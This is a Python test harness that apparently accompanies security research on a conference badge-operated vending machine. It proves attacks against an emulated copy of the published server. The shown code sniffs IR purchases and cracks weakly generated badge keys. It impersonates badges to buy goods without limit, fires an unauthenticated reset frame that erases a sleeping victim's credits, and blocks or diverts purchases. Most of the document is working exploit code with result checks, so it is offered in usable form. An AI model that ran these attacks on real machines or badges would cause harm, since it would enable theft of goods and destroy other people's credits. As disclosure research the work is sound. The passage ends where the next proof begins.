#!/usr/bin/env python3
"""Evil-device proofs: what a device that pretends to be a badge can do to the published vending server.

    python3 harness/evil_proofs.py                # every proof; key searches over the whole 2^32 seed space
    python3 harness/evil_proofs.py --fast         # key searches limited to a window around the answer (NOT blind)
    python3 harness/evil_proofs.py C2 D3          # some proofs, by tag
    python3 harness/evil_proofs.py --long         # also C11 (whole-space search, finds nothing) and R6 (24 variants)
    python3 harness/evil_proofs.py --list

Attacker model. The attacker is a device, not a badge: a Flipper Zero, an IR-serial bridge, any emulator. The
cipher is taken as sound. An unmodified badge appears only as a victim or as the honest peer of a test, and is
always the firmware model in proto/badge.py. Proofs are grouped by what the attacker has, weakest first:

    A  an IR receiver near the machine (key searches: cracker/, and harness/noonce_scan.py when no dump was heard)
    B  an IR transmitter (and receiver)
    C  a device in the badge socket and the keypad, no key
    D  the same with one recovered key
    R  item 33 (the "Red Badge", code 1337) for the device of group D

Every proof runs the UNMODIFIED published Vendo_server.pl (its sha256 is checked) unless its docstring names a
server variant, prints "ok:" lines and raises Fail when a claimed effect did not happen. "Dispensed" always
means the emulated controller board received the dispense command.

What the attacker's steps take as input: frames on the IR link, the keypad, the display, the public server
source, and, in groups D and R, one key. That key is the one a sniffed purchase and the search of A1 return
(one_recovered_key(): run once per process, in a seed window unless A1 itself already ran).
The machine's key file, the inside of a victim's badge and the server's database are read by the test, not by
the attacker, in three places only:
  1. to build the honest badges and the server;
  2. in lines printed as "final check" or "for scale";
  3. to measure an effect (a victim's spent counter or once, a database row, the dispense list).
Classes whose name starts with an underscore are test fixtures (a finger on the keypad, a slow link, an object
moved by hand), not attacker equipment; each says what it stands for.
Two choices were made by the authors with the key file open and are not attacker knowledge: the id 0030 used in
C1 (an id that has a key, at the median session position), and the seed windows of the --fast searches.

Everything here is emulation. The controller board's firmware is not published; proto/vendo_ctrl.py models it
from the design workbook (see EVIL_DEVICE.md, "Limits").
"""
import copy
import hashlib
import json
import os
import re
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

from sim import Sim, load_keys, UPSTREAM  # noqa: E402
import noonce_scan  # noqa: E402
from attacker import EmulatedBadge, GPU_SCAN, ORACLE_SCAN, bitmap_with, crack, sniff_transaction  # noqa: E402
from proto import frame, speck  # noqa: E402
from proto.badge import Badge, MODE_ACTIVE, MODE_SLEEP  # noqa: E402
from proto.drand48 import A as RAND_A, C as RAND_C, MASK48  # noqa: E402
from proto.dump import Dump, FLAG_CON_START, FLAG_EGG, FLAG_QUEST_DONE, spend_confirm_plain  # noqa: E402

SERVER = os.path.join(UPSTREAM, "Vendo_server.pl")
PUBLISHED_SHA256 = "11a134adab353b3f9755a67d59c009c922afa1d7a42cdaf787f7d9cabcfc9405"

# The machine's key file. See the module docstring for the three places where the tests read it.
KEY_FILE = os.path.join(UPSTREAM, "Tymkrs_Cyphercon_2020_keys.txt")
MACHINE_KEYS = load_keys()

ME = 0x01B5          # the badge whose purchase is sniffed in A1; its recovered key is "the one key" of groups D and R
ORACLE_ID = 0x0030   # id claimed in C1. Chosen by the authors from the key file: it has a key, at session position 11
VICTIM = 0x0123      # somebody else's badge
EVENT_ID = 0x0282    # sender of the type-4 frame captured at the event (vectors/captures.json C036)
# Used ONLY by --fast runs to cut the seed search to a window around the answer. A blind run never reads this.
SEED_HINT = {ME: 4245513479, ORACLE_ID: 2978206399, EVENT_ID: 2851492325}


class Fail(Exception):
    pass


def check(cond, msg):
    if not cond:
        raise Fail(msg)
    print("    ok: " + msg)


def note(msg):
    print("    " + msg)


# ---------------------------------------------------------------------------------------------
# What is public: the server source. Item table, display strings and the 7-segment font are read from it.
def _server_tables():
    src = open(SERVER, encoding="latin-1").read()
    inputs = {k: int(v) for k, v in re.findall(r'"([^"]+)"\s*=>\s*(\d+)', re.search(r"my %vend_inputs = \((.*?)\n\);", src, re.S).group(1))}

    def arr(name):
        return [int(x) for x in re.search(r"^my @%s = \(([^)]*)\);" % name, src, re.M).group(1).split(",")]
    strings = {name: re.findall(r'"([^"]*)"', body) for name, body in re.findall(r"^my @(\w+_strings) = \((.*?)\);", src, re.M)}
    font = {ch[-1]: int(bits, 2) for ch, bits in re.findall(r'\$translate\{"(\\?.)"\} = 0b([01]+);', src)}
    return inputs, arr("vend_costs"), arr("vend_row"), arr("vend_col"), strings, font


INPUTS, COSTS, ROWS, COLS, STRINGS, FONT = _server_tables()


def item(code):
    """(item number, price, (row, col)) for a keypad code, from the published table."""
    i = INPUTS[code]
    return i, COSTS[i], (ROWS[i], COLS[i])


def published_server(keys_path=None):
    """A Sim on the unmodified published server; refuses to run if the file is not the published one.
    keys_path gives the server another key file (C10, C11); the server file itself is the same."""
    digest = hashlib.sha256(open(SERVER, "rb").read()).hexdigest()
    if digest != PUBLISHED_SHA256:
        raise Fail("server file is not the published one (sha256 %s)" % digest)
    return Sim(keys_path=keys_path)


def settle(s, quiet=0.5, timeout=20.0):
    """Wait until the server has stopped talking to the socket and to its log for `quiet` seconds."""
    end = time.time() + timeout
    last = (len(s.ir_log), len(s.log), len(s.whixr_rx))
    t_last = time.time()
    while time.time() < end:
        time.sleep(0.05)
        now = (len(s.ir_log), len(s.log), len(s.whixr_rx))
        if now != last:
            last, t_last = now, time.time()
        elif time.time() - t_last >= quiet:
            return True
        if not s.alive():
            return False
    return False


def buy(s, code, timeout=30):
    """One keypad entry, then wait for the server's follow-up scan to finish."""
    r = s.buy(code, timeout=timeout)
    if r["outcome"] != "crashed":
        settle(s)
    return r


def frames_text(log):
    """Short listing of an IR capture: direction, type, length."""
    names = {frame.T_DUMP_REQ: "type 1 dump request", frame.T_DUMP: "type 2 dump", frame.T_SPEND: "type 3 spend request",
             frame.T_CONFIRM: "type 4 spend confirm"}
    out = []
    for d, raw in log:
        f = frame.decode(raw)
        out.append("%s %s from id %04X, %d bytes" % ("machine>socket" if d == "v>b" else "socket>machine",
                                                     names.get(f.type, "type %02X" % f.type), f.badge_id, len(raw)))
    return out


def db_rows(s, sql, args=()):
    con = sqlite3.connect("file:%s?mode=ro" % s.db, uri=True)
    try:
        return con.execute(sql, args).fetchall()
    finally:
        con.close()


def honest_badge(badge_id, credits, awake=False):
    """Somebody's unmodified badge (firmware model) that has honestly met `credits` - 1 other badges."""
    b = Badge(badge_id, MACHINE_KEYS[badge_id], con_started=True, mode=MODE_ACTIVE)
    i = 1
    while len(b.seen) < credits:
        if i != badge_id:
            b.on_ir(frame.Frame(frame.STATUS_CON_START, frame.T_PING, i).encode())
        i += 1
    if not awake:
        b.sleep()                      # 15 minutes since the last button press: in a pocket
    return b


# ---------------------------------------------------------------------------------------------
# Attacker equipment
class KeylessDevice:
    """A device in the badge socket that holds no key.

    The dump is cleartext, so it claims whatever id, once, seen count, spent and flags it is told to. It cannot
    read or answer a spend request; it keeps every one the machine sends (`requests`, raw 21-byte frames).
    """

    def __init__(self, badge_id, once=0x1234, seen=768, spent=0, flags=FLAG_CON_START, egg_from=0):
        self.id, self.once, self.seen, self.spent, self.flags, self.egg_from = badge_id, once, seen, spent, flags, egg_from
        self.requests = []
        self.dumps_sent = 0
        self.after_request = None      # optional hook(device, raw type-3 frame)

    def on_ir(self, raw):
        try:
            f = frame.decode(raw)
        except ValueError:
            return []
        if f.badge_id != frame.VENDO_ID:
            return []
        if f.type == frame.T_DUMP_REQ:
            self.dumps_sent += 1
            d = Dump(flags=self.flags, spent=self.spent & 0xFFFF, egg_from=self.egg_from, bitmap=bitmap_with(self.seen),
                     food=255, state=0x0200, once=self.once)
            return [frame.Frame(frame.STATUS_CON_START, frame.T_DUMP, self.id, d.encode()).encode()]
        if f.type == frame.T_SPEND:
            self.requests.append(bytes(raw))
            if self.after_request:
                self.after_request(self, bytes(raw))
        return []


class Relay:
    """A keyless device in the socket that forwards every frame to a badge somewhere else and every answer back.
    It changes nothing and understands nothing."""

    def __init__(self, far_badge):
        self.far_badge = far_badge
        self.forwarded = []            # (direction, raw)

    def on_ir(self, raw):
        self.forwarded.append(("to badge", bytes(raw)))
        out = [bytes(r) for r in (self.far_badge.on_ir(raw) or [])]
        self.forwarded += [("to machine", r) for r in out]
        return out


class Spender(EmulatedBadge):
    """attacker.EmulatedBadge that never runs out: it shows a full balance at every scan and 'balance - price'
    at the one rescan that follows a payment."""

    def on_ir(self, raw):
        out = super().on_ir(raw)
        if out and raw[7] == frame.T_DUMP_REQ and self.spent:
            self.spent = 0             # that dump was the verify rescan; the next scan shows a full balance again
        return out


class OneKeyDevice:
    """A device in the socket that holds exactly one key, for `key_id`. It answers any request encrypted under
    that key, whatever id it is claiming in its dumps at the time."""

    def __init__(self, key_id, key, seen=768, spent=0):
        self.key_id, self.key = key_id, bytes(key)
        self.claim_id, self.seen, self.spent = key_id, seen, spent
        self.once = 0x4D31
        self.dump_log = []             # (claimed id, once) for every dump sent
        self.requests = []             # plaintext of every request it could read
        self.before_answer = None      # hook(device, plain) -> False to stay silent
        self.after_answer = None       # hook(device, amount)

    def on_ir(self, raw):
        try:
            f = frame.decode(raw)
        except ValueError:
            return []
        if f.badge_id != frame.VENDO_ID:
            return []
        if f.type == frame.T_DUMP_REQ:
            self.once = (self.once * 75 + 74) % 65537 or 0x4321
            self.dump_log.append((self.claim_id, self.once & 0xFFFF))
            d = Dump(flags=FLAG_CON_START, spent=self.spent & 0xFFFF, bitmap=bitmap_with(self.seen), food=255,
                     state=0x0200, once=self.once & 0xFFFF)
            return [frame.Frame(frame.STATUS_CON_START, frame.T_DUMP, self.claim_id, d.encode()).encode()]
        if f.type == frame.T_SPEND:
            p = speck.decrypt(self.key, f.data)
            if sum(p) & 0xFF or ((p[0] << 8) | p[1]) != self.key_id:
                return []              # not under the one key it has
            self.requests.append(bytes(p))
            if self.before_answer and self.before_answer(self, bytes(p)) is False:
                return []
            amount = (p[4] << 8) | p[5]
            plain = spend_confirm_plain(self.key_id, p[6:9], amount, ((p[2] ^ 0xA5) << 8) | (p[3] ^ 0x5A))
            reply = frame.Frame(frame.STATUS_CON_START, frame.T_CONFIRM, self.key_id, speck.encrypt(self.key, plain)).encode()
            if self.after_answer:
                self.after_answer(self, amount)
            return [reply]
        return []


def ir_read_badge(badge):
    """IR transmitter and receiver pointed at a badge: one type-1 frame carrying the machine's id 0x02FF.
    Returns what the reply says in the clear: (id, once, seen count, spent)."""
    replies = badge.on_ir(frame.Frame(0x00, frame.T_DUMP_REQ, frame.VENDO_ID).encode())
    if not replies:
        return None
    f = frame.decode(replies[0])
    d = Dump.decode(f.data)
    return f.badge_id, d.once, d.interaction_cnt, d.spent


# ---------------------------------------------------------------------------------------------
# Key recovery with the real cracker binaries
_gpu_ok = None


def build_cracker():
    p = subprocess.run(["make", "-C", os.path.join(ROOT, "cracker")], capture_output=True, text=True)
    if p.returncode != 0 or not os.path.exists(ORACLE_SCAN):
        raise Fail("make -C cracker failed: " + (p.stdout + p.stderr)[-300:])


def gpu_usable():
    """True if gpu_scan exists and finds a key on this machine. The test vector is made here: a key from the
    weak generator (seed 4242, position 2) and a request encrypted under it. No badge's key is involved."""
    global _gpu_ok
    if _gpu_ok is None:
        _gpu_ok = False
        if os.path.exists(GPU_SCAN):
            from proto.drand48 import key_stream
            key = dict(key_stream(4242, 3))[2]
            plain = bytes([0x00, 0x07, 0x5A, 0xA5, 0x00, 0x0A, 0x11, 0x22, 0x33])
            plain += bytes([(-sum(plain)) & 0xFF])
            req = frame.Frame(0x00, frame.T_SPEND, frame.VENDO_ID, speck.encrypt(key, plain)).encode()
            try:
                p = subprocess.run([GPU_SCAN, "--type3", req.hex(), "--badge-id", "0x0007", "--dump-once", "5aa5", "--credits", "10",
                                    "--start", "0", "--end", "9999", "--quiet"], capture_output=True, text=True, timeout=120)
                _gpu_ok = ("key=" + key.hex()) in p.stdout
            except (OSError, subprocess.TimeoutExpired):
                _gpu_ok = False
    return _gpu_ok


def _seed_range(blind, hint_id, window):
    if window is not None:
        return window
    if blind:
        return 0, 0xFFFFFFFF
    return max(SEED_HINT[hint_id] - (1 << 22), 0), min(SEED_HINT[hint_id] + (1 << 22), 0xFFFFFFFF)


def searched(blind):
    return "whole 2^32 seed space" if blind else "NOT blind: seed window around the answer"


def recover_key(badge_id, once, type3, type4=None, price=None, blind=True, window=None, keys_per_seed=104):
    """Run gpu_scan (or oracle_scan) on what the attacker holds. Returns (key, seed, position, seconds, tool).

    Inputs are only things the attacker has: the id and once of a cleartext dump, the encrypted request, and
    optionally the encrypted reply (a sniffed purchase) or the price of the item (known to whoever pressed the
    keys). With neither, the scanner tries every price of the 2022 table.
    blind=False narrows the seed range around SEED_HINT and is not a zero-knowledge run; window=(lo, hi) sets
    the seed range outright. keys_per_seed is the number of session positions tried (the tools' default, 104).
    """
    build_cracker()
    gpu = gpu_usable()
    tool = "gpu_scan" if gpu else "oracle_scan"
    start, end = _seed_range(blind, badge_id, window)
    t0 = time.time()
    if type4 is not None:
        tx = {"badge_id": badge_id, "once": once, "type3": type3, "type4": type4}
        key, seed, pos, out = crack(tx, start=start, end=end, gpu=gpu, keys_per_seed=keys_per_seed)
    else:
        cmd = [GPU_SCAN if gpu else ORACLE_SCAN, "--type3", type3.hex(), "--badge-id", "0x%04x" % badge_id,
               "--dump-once", "%04x" % once, "--start", str(start), "--end", str(end),
               "--keys-per-seed", str(keys_per_seed), "--quiet"]
        if price is not None:
            cmd += ["--credits", str(price)]
        p = subprocess.run(cmd, capture_output=True, text=True)
        key = seed = pos = None
        for line in p.stdout.splitlines():
            if line.startswith("MATCH"):
                kv = dict(tok.split("=", 1) for tok in line.split()[1:] if "=" in tok)
                key, seed, pos = bytes.fromhex(kv["key"]), int(kv["seed32"]), int(kv["key_index"])
                break
    return key, seed, pos, time.time() - t0, tool


def recover_key_without_dump(type3, type4, blind=True, window=None):
    """The same search from a spend request and its reply alone (no dump, so no once): harness/noonce_scan.py.
    The id comes from the cleartext header of the type 4. Returns (key, seed, position, seconds, tool)."""
    start, end = _seed_range(blind, (type4[8] << 8) | type4[9], window)
    t0 = time.time()
    try:
        key, seed, pos, tool, _ = noonce_scan.scan(type3, type4, start=start, end=end)
    except noonce_scan.NoOnceError as e:
        raise Fail(str(e))
    return key, seed, pos, time.time() - t0, tool


_recovered = {}


def one_recovered_key():
    """The one key of groups D and R: that of badge 01B5, obtained the way A1 obtains it. An honest badge buys
    once on the published server, the IR link is recorded, and the scanner is run on the recording. Done once
    per process; the search is cut to a seed window (A1 is the proof that it also works blind)."""
    if ME not in _recovered:
        victim = honest_badge(ME, 30, awake=True)
        with published_server() as s:
            if not s.insert_and_wait(victim) or buy(s, "5663")["outcome"] != "vended":
                raise Fail("the honest purchase that the key is recovered from did not go through")
            tx = sniff_transaction(list(s.ir_log))
        key = recover_key(tx["badge_id"], tx["once"], tx["type3"], type4=tx["type4"], blind=False)[0]
        if key is None:
            raise Fail("no key recovered from the sniffed purchase")
        _recovered[ME] = key
        note("the one key in hand: id %04X, recovered from a sniffed purchase as in A1 (seed window, not blind)" % ME)
    return _recovered[ME]


def buy_without_limit(s, device, n=16, code="8675309"):
    """n purchases in a row by a device that is not a badge. Returns the total price paid in claimed credits."""
    _, price, slot = item(code)
    got, missed = 0, []
    for i in range(n):
        r = buy(s, code)
        if r["outcome"] == "vended" and r["dispensed"] == slot:
            got += 1
        else:                          # kept for the failure message: which attempt, and what the server said
            missed.append("attempt %d: %s, server log: %s" % (i + 1, r["outcome"], " | ".join(r["log"].split("\n")[-4:])))
    check(got == n, "%d of %d purchases of a %d-credit item dispensed, %d credits in all: more than the 768 a dump can show%s"
          % (got, n, price, n * price, "".join("; " + m for m in missed)))
    return n * price


# ---------------------------------------------------------------------------------------------
# A: an IR receiver near the machine
def A1_sniff_chain(blind=True):
    """S3, S7. Listen to one honest purchase, recover that badge's key, then buy as that badge.

    Attacker has: an IR receiver in view of the machine during one purchase by somebody else; afterwards a
    device for the socket and the keypad. No key file, no knowledge of the badge.
    Captured here: the badge's dump (cleartext id and once), the machine's spend request and the badge's reply.
    Any two of the three that include the spend request are enough: see A2 and A3.
    """
    victim = honest_badge(ME, 30, awake=True)
    with published_server() as s:
        check(s.insert_and_wait(victim), "an honest badge (firmware model) is scanned by the published server")
        r = buy(s, "5663")
        check(r["outcome"] == "vended", "its owner buys a 1-credit item")
        heard = list(s.ir_log)                    # everything that crossed the socket's IR link, both directions
        s.remove()
        for line in frames_text(heard):
            note("heard: " + line)
        tx = sniff_transaction(heard)             # attacker.py: uses only what is on the air
        note("kept: id %04X, once %04X, request block %s, reply block %s"
             % (tx["badge_id"], tx["once"], tx["type3"][10:20].hex(), tx["type4"][10:20].hex()))
        key, seed, pos, dt, tool = recover_key(tx["badge_id"], tx["once"], tx["type3"], type4=tx["type4"], blind=blind)
        check(key is not None, "%s returned a key in %.1f s (%s)" % (tool, dt, searched(blind)))
        note("key %s, generator seed %d, session position %d" % (key.hex(), seed, pos))
        device = Spender(tx["badge_id"], key, cnt=768, spent=0)
        check(s.insert_and_wait(device), "the server scans a device that is not a badge and claims that id with 768 credits")
        buy_without_limit(s, device)
        check(victim.spent == 1, "the real badge was debited once, by its owner's own purchase, and never again")
    check(key == MACHINE_KEYS[ME], "final check: the recovered key equals the key-file entry for id %04X" % ME)
    _recovered[ME] = key
    return {"tool": tool, "seconds": dt, "blind": blind}


def A2_event_capture_gives_a_key(blind=True):
    """S3, S7. The two frames captured near the real machine in 2022 give that badge's key, and the published
    server sells to a device that uses it.

    Attacker had: a HackIR serial bridge near the machine at the event (vectors/captures.json, frames C035 and
    C036, "sniffed at the con 2022-04-29"): one spend request and the reply to it. The badge's dump was not
    captured, so the once is not known; the id is in the clear in the header of the reply.
    Search: harness/noonce_scan.py, the cracker's scanners with the comparison of the once left out.
    """
    caps = {c["id"]: c for c in json.load(open(os.path.join(ROOT, "vectors", "captures.json")))}
    req, rep = bytes.fromhex(caps["C035"]["hex"]), bytes.fromhex(caps["C036"]["hex"])
    check("HackIR" in caps["C035"]["origin"] and "sniffed at the con" in caps["C035"]["links"]["context"],
          "frames C035 and C036 are recorded as captured with a HackIR bridge at the event")
    f3, f4 = frame.decode(req), frame.decode(rep)
    check((f3.type, f3.badge_id, len(req)) == (frame.T_SPEND, frame.VENDO_ID, 21), "C035 is a well-formed type 3 from the machine's id 02FF")
    check((f4.type, len(rep)) == (frame.T_CONFIRM, 21), "C036 is a well-formed type 4; its cleartext header names badge id %04X" % f4.badge_id)
    check("not in repo" in caps["C035"]["links"]["dump"], "the badge's dump was not saved with them: the once is unknown")

    key, seed, pos, dt, tool = recover_key_without_dump(req, rep, blind=blind)
    check(key is not None, "%s returned a key from those two frames in %.1f s (%s)" % (tool, dt, searched(blind)))
    note("key %s, generator seed %d, session position %d" % (key.hex(), seed, pos))
    p3, p4 = speck.decrypt(key, f3.data), speck.decrypt(key, f4.data)
    check(sum(p3) & 0xFF == 0 and sum(p4) & 0xFF == 0 and bytes(p3[:2]) == bytes(p4[:2]) == bytes([f4.badge_id >> 8, f4.badge_id & 0xFF]),
          "under that key both blocks have a zero checksum and name id %04X" % f4.badge_id)
    check(bytes(p3[6:9]) == bytes(p4[2:5]) and bytes(p3[4:6]) == bytes(p4[5:7]) == b"\x00\x4b",
          "they are the two halves of one 75-credit purchase (same three random bytes); the once had been %s" % bytes(p3[2:4]).hex())

    device = Spender(f4.badge_id, key, cnt=768, spent=0)
    with published_server() as s:
        check(s.insert_and_wait(device), "the published server scans a device claiming id %04X with 768 credits" % f4.badge_id)
        buy_without_limit(s, device)
        check(s.spending_rows()[-1][0] == "%04X" % f4.badge_id, "the sales are logged against id %04X" % f4.badge_id)
    check(f4.badge_id == EVENT_ID and key == MACHINE_KEYS[EVENT_ID], "final check: the recovered key equals the key-file entry for id %04X" % EVENT_ID)
    return {"tool": tool, "seconds": dt, "blind": blind}


def A3_two_frames_are_enough(blind=True):
    """S3. Of the three frames of a purchase, the spend request plus either one of the other two gives the key.

    Attacker has: an IR receiver in view of the machine during one purchase by somebody else. It does not know
    what was bought.
    (i)  dump + spend request, reply missed: cracker scanner as shipped; the price is not given, so every price
         of the 2022 table is tried.
    (ii) spend request + reply, dump missed: harness/noonce_scan.py; the id comes from the reply's header.
    """
    victim = honest_badge(ME, 60, awake=True)
    with published_server() as s:
        check(s.insert_and_wait(victim), "an honest badge (firmware model) is scanned by the published server")
        check(buy(s, "42")["outcome"] == "vended", "its owner buys something (code 42; the attacker does not know which item)")
        tx = sniff_transaction(list(s.ir_log))
    k1, seed1, pos1, dt1, tool1 = recover_key(tx["badge_id"], tx["once"], tx["type3"], blind=blind)
    check(k1 is not None, "(i) dump + spend request, no reply, price not given: %s returned a key in %.1f s (%s)" % (tool1, dt1, searched(blind)))
    k2, seed2, pos2, dt2, tool2 = recover_key_without_dump(tx["type3"], tx["type4"], blind=blind)
    check(k2 is not None, "(ii) spend request + reply, no dump: %s returned a key in %.1f s (%s)" % (tool2, dt2, searched(blind)))
    check(k1 == k2 and (seed1, pos1) == (seed2, pos2), "both give the same key %s (seed %d, position %d)" % (k1.hex(), seed1, pos1))
    f4 = frame.decode(tx["type4"])
    other_reply = frame.Frame(f4.status, f4.type, f4.badge_id, bytes([f4.data[0] ^ 0x01]) + bytes(f4.data[1:])).encode()
    k3 = recover_key_without_dump(tx["type3"], other_reply, window=_seed_range(False, ME, None))[0]
    check(k3 is None, "control for (ii), in a seed window around the answer: with one bit of the reply changed, no key is returned")
    check(k1 == MACHINE_KEYS[ME], "final check: it equals the key-file entry for id %04X" % ME)
    return {"tools": (tool1, tool2), "seconds": (dt1, dt2), "blind": blind}


# ---------------------------------------------------------------------------------------------
# B: an IR transmitter (and receiver)
def B1_read_any_badge():
    """Building block for C2 and C3 (WRITEUP B1, B6). One frame makes any badge in view send its whole state.

    Attacker has: an IR transmitter and receiver within reach of somebody's badge. No key, no machine.
    Sent: type 1 with sender id 0x02FF. Received: type 2, 145 bytes, cleartext, with a fresh once.
    """
    victim = honest_badge(VICTIM, 120)
    check(victim.mode == MODE_SLEEP, "the victim's badge is asleep (no button press for 15 minutes)")
    got = ir_read_badge(victim)
    check(got is not None, "it answers a dump request that merely claims sender id 0x02FF")
    bid, once, seen, spent = got
    check((bid, seen, spent) == (VICTIM, 120, 0), "the reply gives its id %04X, %d ids seen and %d spent in the clear" % (bid, seen, spent))
    check(once == victim.once, "and the once it will accept in its next spend request: %04X" % once)
    got2 = ir_read_badge(victim)
    check(got2[1] != once and got2[1] == victim.once, "every dump request draws a new once (%04X): the last reader holds the valid one" % got2[1])
    check(victim.spent == 0 and len(victim.seen) == 120, "on a sleeping badge reading changed nothing but the once")
    awake = honest_badge(VICTIM, 120, awake=True)
    got3 = ir_read_badge(awake)
    check(got3 is not None and got3[0] == VICTIM and got3[1] == awake.once, "an awake badge answers the same way")
    check(len(awake.seen) == 121 and got3[2] == 121 and frame.VENDO_ID in awake.seen,
          "an awake badge is changed by being read: it counts the sender id 02FF as a badge met (120 ids seen became 121)")


def B2_paid_not_vended():
    """S14. A few IR frames during a victim's purchase: the victim pays and the machine vends nothing.

    Attacker has: an IR transmitter. ASSUMED: its light reaches a badge that is sitting in the machine's
    socket (only a real machine can confirm that). The victim's badge is awake (button pressed in the last
    15 minutes). Sent: type-0 pings from four sender ids, at any moment between the machine's scan and the end
    of the purchase. The attacker does not know which ids the badge has met; one new id among them is enough.
    """
    pings = [frame.Frame(frame.STATUS_CON_START, frame.T_PING, i).encode() for i in (0x00F7, 0x0155, 0x0201, 0x02A1)]
    victim = honest_badge(VICTIM, 120, awake=True)
    with published_server() as s:
        rows0 = len(s.spending_rows())
        check(s.insert_and_wait(victim), "the victim's badge is scanned")
        c0 = s.badge_row(VICTIM)[0]
        note("balance at the scan: %d credits" % c0)
        for p in pings:
            victim.on_ir(p)
        r = buy(s, "42")
        check(victim.spent == 25, "the victim enters code 42 and the badge is debited 25")
        m = re.search(r"(-?\d+) - 25 != (-?\d+)", r["log"])
        check(r["dispensed"] is None and "Error credits not reduced" in r["log"] and m is not None and int(m.group(1)) == c0
              and int(m.group(2)) > c0 - 25,
              "the server refuses the sale after the debit: its rescan shows %s, not %d - 25" % (m.group(2) if m else "?", c0))
        check(len(s.spending_rows()) == rows0, "no sale is recorded")
    with published_server() as s:
        print("  control: the same frames at a sleeping badge")
        victim = honest_badge(VICTIM, 120, awake=False)
        s.insert_and_wait(victim)
        for p in pings:
            victim.on_ir(p)
        r = buy(s, "42")
        check(r["outcome"] == "vended" and victim.spent == 25, "a sleeping badge ignores the pings and the purchase goes through")


def B3_reset_in_socket():
    """S15. The unauthenticated reset frame, fired at a badge in the socket: its next purchase is paid, not
    vended, and its database balance goes negative.

    Attacker has: an IR transmitter. ASSUMED, as in B2: its light reaches a badge sitting in the socket.
    Sent: type DE, sender id ADBE, data EF 29 D6 A2 (the factory-reset frame; it also wipes the badge's game).
    """
    victim = honest_badge(VICTIM, 120, awake=True)
    with published_server() as s:
        check(s.insert_and_wait(victim), "the victim's badge is scanned: %d credits" % victim.available())
        victim.on_ir(frame.reset_frame())
        r = buy(s, "42")
        check(victim.spent == 25 and r["dispensed"] is None, "the badge still pays 25 for code 42 and nothing is vended")
        check(s.badge_row(VICTIM)[0] == -25, "the server now records that badge with -25 credits")


def B4_reset_frame_anywhere():
    """S15 without the socket. The same reset frame at a badge anywhere in range: its credits are gone.

    Attacker has: an IR transmitter within reach of somebody's badge, which is asleep in a pocket. No light into
    the socket, no receiver, no key, no machine. Sent: one frame, type DE, sender id ADBE, data EF 29 D6 A2.
    """
    victim = honest_badge(VICTIM, 120)
    check(victim.mode == MODE_SLEEP and victim.available() == 120, "the victim's badge is asleep and holds 120 credits")
    victim.on_ir(frame.reset_frame())
    check(len(victim.seen) == 0 and victim.flags == 0, "after the one frame its list of badges met is empty and its flags are cleared")
    with published_server() as s:
        check(s.insert_and_wait(victim), "later its owner puts it in the machine; the published server scans it")
        check(s.badge_row(VICTIM) == (0, 0, "0000"), "the server records 0 credits for it")
        r = buy(s, "42")
        check(r["outcome"] == "insufficient" and r["dispensed"] is None, "code 42 (price 25): 'insufficient credits', nothing vended")
    victim.power_cycle()
    check(victim.available() == 1, "after a battery change it has 1 credit (its own id): the 120 do not come back")
    with published_server() as s:
        print("  control: a badge that was not sent the frame")
        other = honest_badge(VICTIM, 120)
        s.insert_and_wait(other)
        check(buy(s, "42")["outcome"] == "vended", "the same purchase goes through")


def B5_dump_request_blocks_purchase():
    """One dump request at a badge in the socket, between the machine's scan and its spend request: that
    purchase fails and nobody pays.

    Attacker has: an IR transmitter (no receiver needed). ASSUMED, as in B2: its light reaches a badge sitting
    in the socket. Sent: type 1 with sender id 0x02FF. The badge draws a new once for every dump request, so
    the once in the machine's record is no longer the one the badge will accept.
    """
    request = frame.Frame(0x00, frame.T_DUMP_REQ, frame.VENDO_ID).encode()
    victim = honest_badge(VICTIM, 120)
    with published_server() as s:
        check(s.insert_and_wait(victim), "the victim's badge is scanned")
        settle(s)
        once_at_scan = victim.once
        with s.lock:
            for reply in victim.on_ir(request):          # the badge answers into the socket; the machine hears that too
                s.ctrl.ir_receive(reply)
        check(victim.once != once_at_scan, "after the attacker's frame the badge holds a new once; the machine holds the old one")
        settle(s)
        r = buy(s, "42")
        check(r["outcome"] == "crypto_error" and r["dispensed"] is None, "the owner enters code 42: crypto error, nothing vended")
        check(victim.spent == 0, "the badge ignored the machine's request and was not debited")
        check(s.alive(), "the server is still running")
    with published_server() as s:
        print("  control: no frame from the attacker")
        other = honest_badge(VICTIM, 120)
        s.insert_and_wait(other)
        check(buy(s, "42")["outcome"] == "vended", "the same purchase goes through")


# ---------------------------------------------------------------------------------------------
# C: a device in the socket and the keypad, no key
def C1_zero_knowledge_chain(blind=True):
    """S4, S5, S7. The machine encrypts for whoever is in the socket: one frame from it yields a badge key.

    Attacker has: a device that fits the socket, the keypad, and the public protocol and price table.
    No key file, no sniffed traffic, no badge. It needs one id that has a key on the machine (551 of 768 do;
    the id of any badge it has read or heard will do, see B1 and A1; a wrong guess ends the server, see C4).
    The id used here, 0030, was picked by the authors from the key file: it has a key, and its key sits at
    session position 11, the median of the 2022 file. The search goes through session positions in order, so
    its time grows with the position; C10 and C11 give the limits.
    """
    _, price, _ = item("5663")
    chosen_once = 0xC0DE
    device = KeylessDevice(ORACLE_ID, once=chosen_once, seen=768)
    check(not hasattr(device, "key"), "the device holds no key")
    with published_server() as s:
        check(s.insert_and_wait(device), "the server accepts a dump claiming id %04X, once %04X and 768 credits" % (ORACLE_ID, chosen_once))
        r = buy(s, "5663")
        check(len(device.requests) == 1, "after code 5663 (price %d) the machine sends a spend request to the device" % price)
        check(r["outcome"] == "crypto_error" and r["dispensed"] is None, "the device cannot answer; the server reports a crypto error and vends nothing")
        request = device.requests[0]
        note("the single frame the attacker holds: %s" % request.hex())
        s.remove()

        key, seed, pos, dt, tool = recover_key(ORACLE_ID, chosen_once, request, price=price, blind=blind)
        check(key is not None, "%s returned a key from that one frame in %.1f s (%s)" % (tool, dt, searched(blind)))
        note("key %s, generator seed %d, session position %d" % (key.hex(), seed, pos))

        badge = Spender(ORACLE_ID, key, cnt=768, spent=0)
        check(s.insert_and_wait(badge), "the device now claims the same id with the recovered key")
        r = buy(s, "5663")
        check(r["outcome"] == "vended" and r["dispensed"] == item("5663")[2], "it answers the handshake and the server dispenses")
        buy_without_limit(s, badge)
    check(key == MACHINE_KEYS[ORACLE_ID], "final check: the recovered key equals the key-file entry for id %04X" % ORACLE_ID)
    return {"tool": tool, "seconds": dt, "blind": blind}


def C2_victim_debit():
    """S6. Somebody else's badge is debited with no key, using the machine as the oracle.

